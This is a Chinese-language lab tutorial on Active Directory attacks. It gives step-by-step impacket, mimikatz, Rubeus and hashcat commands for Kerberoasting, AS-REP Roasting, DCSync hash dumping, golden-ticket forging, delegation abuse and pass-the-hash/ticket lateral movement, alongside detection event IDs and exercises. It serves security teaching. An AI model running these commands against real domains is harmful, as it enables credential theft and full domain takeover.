攻击类型
========================================

本节导学
----------------------------------------

学完本节，你能画出一条从普通域用户到域控的可行路线，并把 Kerberoasting、AS-REP Roasting、DCSync、黄金票据四件事各自讲成"条件—步骤—判读"三段。前置知识是 ``auth/kerberos`` 里的 AS/TGS 流程、``windows/domain/proto`` 里的 NTLM 报文，以及 ``windows/domain/domain`` 里的域与信任结构。真实工作中，域内攻击的顺序不是"哪个厉害先打哪个"，而是"手上有什么条件就走哪条路"。

原理
----------------------------------------

域内认证可以类比成游乐园的通票体系：进园时在售票口出示身份证换一张通票（TGT，由 KDC 的 krbtgt 账户密钥加密），玩每个项目时用通票换该项目的单次票（TGS，用该项目服务账号的密钥加密），项目入口只验单次票。

两个结构上的事实决定了大部分攻击：第一，TGS 是用服务账号口令派生的密钥加密的，谁能拿到 TGS 就能离线爆破服务账号口令；第二，域控之间靠目录复制协议同步数据，只要拿到复制权限，就等于能导出全域哈希。

因果链很短：票据的加密材料来自账号口令，而账号口令的强弱、SPN 的注册情况、预认证的开关、复制权限的授予范围，全是可枚举的配置项。攻击者做的事就是找"配置给了能力但没人打算给"的地方。

分类与判断
----------------------------------------

- 离线爆破类：Kerberoasting、AS-REP Roasting，判据是能否在不触发登录失败的情况下拿到可离线破解的密文。
- 数据库导出类：DCSync，判据是当前身份是否具备复制权限或可写 DACL。
- 票据伪造类：黄金票据、白银票据，判据是是否掌握 krbtgt 或服务账号密钥，以及票据有效期。
- 委派滥用类：非约束、约束、基于资源的约束委派，判据是目录中哪些对象配置了委派属性。
- 中继与协议类：NTLM Relay、PTH、PTT，判据是目标是否强制签名、是否存在可中继的认证流量。

前置知识速查
----------------------------------------

- 票据查看：``klist`` 列出当前会话缓存，``klist purge`` 清空。
- SPN 查询：``setspn -T DOMAIN -Q */*`` 列出域内全部 SPN。
- 预认证属性：``Get-ADUser -Filter * -Properties DoesNotRequirePreAuth`` 找出关闭预认证的账号。
- 复制权限：在 BloodHound 里看 ``DCSync`` 边，比手工查 ACL 快得多。
- 常用工具：``impacket`` 系列、``Rubeus``、``mimikatz``、``BloodHound``。

环境准备
----------------------------------------

- 靶场：``GOAD`` 一条命令拉起多域环境，或用自建域控 ``DC_IP`` 加两台成员机。
- 账号：普通域用户 ``USER``，口令 ``PASS``，域名 ``DOMAIN``，全部按实际替换。
- 工具：在 Linux 攻击机装 ``impacket``，在 Windows 成员机放 ``Rubeus.exe`` 与 ``mimikatz``。
- 前提：先确认本机能解析 ``DOMAIN`` 且 88/389/445 可达，否则所有命令都会报连接失败。

分步实操
----------------------------------------

第一步：画出攻击面
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

先做信息收集，再决定打哪条路，不要一上手就抓票据。

::

    # Linux 侧
    bloodhound-python -u USER -p PASS -d DOMAIN -ns DC_IP -c All
    # Windows 侧
    .\SharpHound.exe -c All

应看到：BloodHound 导入后出现多条从当前用户出发的边，例如 ``MemberOf``、``GenericAll``、``ForceChangePassword``、``DCSync``。判读方式是看最短路径是否经过"可控对象"，一条 3 跳内的路径通常比硬啃域控现实。

第二步：Kerberoasting
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

条件：域内存在注册了 SPN 的服务账号，通常是 SQL 服务、Web 服务或运维脚本用的账号；普通域用户即可发起，不需要任何特权。

步骤：

::

    # 请求所有可爆破的 TGS，输出为 hashcat 可识别的格式
    GetUserSPNs.py DOMAIN/USER:PASS -dc-ip DC_IP -request
    # 离线破解
    hashcat -m 13100 spn.txt WORDLIST

应看到：返回一串以 ``$krb5tgs$23$`` 开头的密文。判读：拿到密文就等于拿到离线爆破的机会，能否出结果只取决于服务账号口令强度；如果账号口令是 25 位以上随机串，这条路直接放弃。这一步不会产生登录失败，只会在域控留下 4769 事件。

第三步：AS-REP Roasting
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

条件：账号显式设置了"不要求 Kerberos 预身份验证"，典型是早期为兼容老系统而改过的账号。

步骤：

::

    GetNPUsers.py DOMAIN/ -usersfile users.txt -dc-ip DC_IP -format hashcat -no-pass
    hashcat -m 18200 asrep.txt WORDLIST

应看到：对关闭预认证的账号返回 ``$krb5asrep$23$`` 密文，对其他账号返回"需要预认证"的报错。判读：只有报错消失、密文出现的那几个账号才有价值；这一步完全不需要任何凭据，是最省成本的入口。

第四步：DCSync
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

条件：当前身份属于 Domain Admins、Enterprise Admins、Administrators，或者是域控计算机账户，或者被直接授予了三条复制 DACL；也可以先通过 ``WriteDacl`` 给自己加上这三条权限。

步骤：

::

    # 直接同步指定账号的哈希
    secretsdump.py DOMAIN/USER:PASS@DC_IP -just-dc-user krbtgt
    # 或已在域内落地时用 mimikatz
    lsadump::dcsync /domain:DOMAIN /user:DOMAIN\krbtgt

应看到：返回 ``krbtgt:502:aad3b...:b7f0...:::`` 形式的 NTLM 哈希。判读：拿到 krbtgt 哈希即可伪造任意用户的 TGT，这是"游戏结束"级别的结果；如果只返回 ``Access denied``，说明复制权限不足，回到第一步找 ``DCSync`` 边或 ``WriteDacl`` 路径。

第五步：黄金票据
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

条件：已掌握 krbtgt 的 NTLM 哈希与域 SID；不需要域内任何主机权限，只需要能连到域控。

步骤：

::

    # 取域 SID
    lookupsid.py DOMAIN/USER:PASS@DC_IP | head
    # 伪造 TGT 并注入当前会话
    ticketer.py -nthash KRBTGT_HASH -domain-sid DOMAIN_SID -domain DOMAIN USER
    export KRB5CCNAME=USER.ccache
    psexec.py DOMAIN/USER@DC_IP -k -no-pass

应看到：``psexec`` 直接拿到域控的 SYSTEM shell，且不需要输入任何口令。判读：成功的标志是票据被接受；失败常见原因是域 SID 取错或票据时间偏移超过 5 分钟，先校时再重试。

第六步：委派滥用
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

条件：目录中存在配置了委派的对象，非约束委派最危险，因为被委派的主机会缓存来访用户的 TGT。

::

    # 找非约束委派主机
    Get-DomainComputer -Unconstrained
    # 找约束委派与协议转换
    Get-DomainUser -TrustedToAuth

应看到：列出若干主机名或账号名。判读：非约束委派主机可作为"票据收集器"，诱导高权限账号访问它即可拿到其 TGT；约束委派要看是否开启协议转换，开启时可用 S4U2Self 加 S4U2Proxy 冒充任意用户访问被委派服务。

第七步：横向与票据复用
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    # 哈希传递
    psexec.py -hashes :NTLM_HASH DOMAIN/USER@TARGET
    # 票据传递
    export KRB5CCNAME=USER.ccache
    wmiexec.py -k -no-pass DOMAIN/USER@TARGET

应看到：命令在目标上执行并回显。判读：PTH 成功说明目标未启用凭据保护且账号口令未改；PTT 成功说明票据未过期且目标接受该服务票据。

其他攻击类型速览
----------------------------------------

- 白银票据：伪造 TGS 而不是 TGT，只需要目标服务的机器账户哈希，因此只能访问特定服务，隐蔽性高于黄金票据但权限面窄。
- DCShadow：把自己注册成域控并推送恶意对象，需要域管或复制权限，常用于植入不易被删除的后门对象。
- DCSync 的协议基础：域控之间通过 ``DRSR`` 的 ``GetNCChanges`` 请求同步数据，非域控机器发起该请求就是典型的检测特征。
- NTLM Relay 与签名：中继能否成功取决于目标是否强制 SMB/LDAP 签名，未强制签名的机器是天然的接收端。
- 常见漏洞入口：Zerologon、PrintNightmare、ProxyShell、ProxyLogon、SMBGhost、NoPac 组合、ADCS 相关 ESC，详见 ``windows/domain/adcs``。

验证与判读
----------------------------------------

- 成功判据：命令以目标身份返回结果，且票据或哈希可重复使用；仅"报错变成另一种报错"不算成功。
- 失败先查三件事：DNS 是否解析到正确域控；时间偏差是否在 5 分钟内；账号是否被锁定或口令已轮换。
- ``KRB_AP_ERR_SKEW`` 一律先校时；``STATUS_LOGON_FAILURE`` 先确认口令与账号状态；``RPC_S_SERVER_UNAVAILABLE`` 先确认 445/135 可达。
- 记录留痕：Kerberoasting 对应 4769，AS-REP 对应 4768，DCSync 对应 4662 与目录服务访问，黄金票据表现为异常短时间内的多主机登录。

常见坑
----------------------------------------

- 请求 TGS 返回空：现象是没有可用条目，原因是账号没有 SPN 或当前用户无权读该属性。
- 破解跑不出结果：现象是 hashcat 报错或进度为零，原因是哈希格式与 ``-m`` 类型不匹配。
- DCSync 被拒绝：现象是 ``Access denied``，原因是只有 ``Replicating Directory Changes`` 而没有 ``-All``。
- 票据注入后仍要求口令：现象是重复弹认证，原因是票据未放进正确的 ``KRB5CCNAME`` 或缓存未清理。
- 委派攻击拿不到 TGT：现象是诱导访问后无票据，原因是被诱导账号本身已在目标主机缓存过票据。

练习
----------------------------------------

1. 在 GOAD 环境里用普通域用户完成一次 Kerberoasting，并写出 4769 事件里可用于检测的三个字段。
2. 找出域内所有关闭预认证的账号，解释它们为什么通常来自老系统兼容配置。
3. 用 BloodHound 找一条三跳内到 Domain Admins 的路径，逐跳说明每跳用的权限关系。
4. 复现黄金票据，然后用 ``klist`` 与域控日志分别验证票据的存在与被使用。
5. 综合题：在启用 SMB 签名的域里，把 PTH 换成 PTT 完成横向，并说明为什么签名策略会挡住前者挡不住后者。

小结
----------------------------------------

原理是"票据密钥来自账号口令、复制权限等于全域哈希"，判据是"手上有什么条件"而不是"哪个攻击最出名"，动作是按条件—步骤—判读逐条验证。域内攻击的胜负往往取决于信息收集的质量，而不是工具的新旧。

参考链接
----------------------------------------

- `MITRE ATT&CK Steal or Forge Kerberos Tickets <https://attack.mitre.org/techniques/T1558/>`_
- `impacket <https://github.com/fortra/impacket>`_
- `BloodHound <https://github.com/SpecterOps/BloodHound>`_
- `Rubeus <https://github.com/GhostPack/Rubeus>`_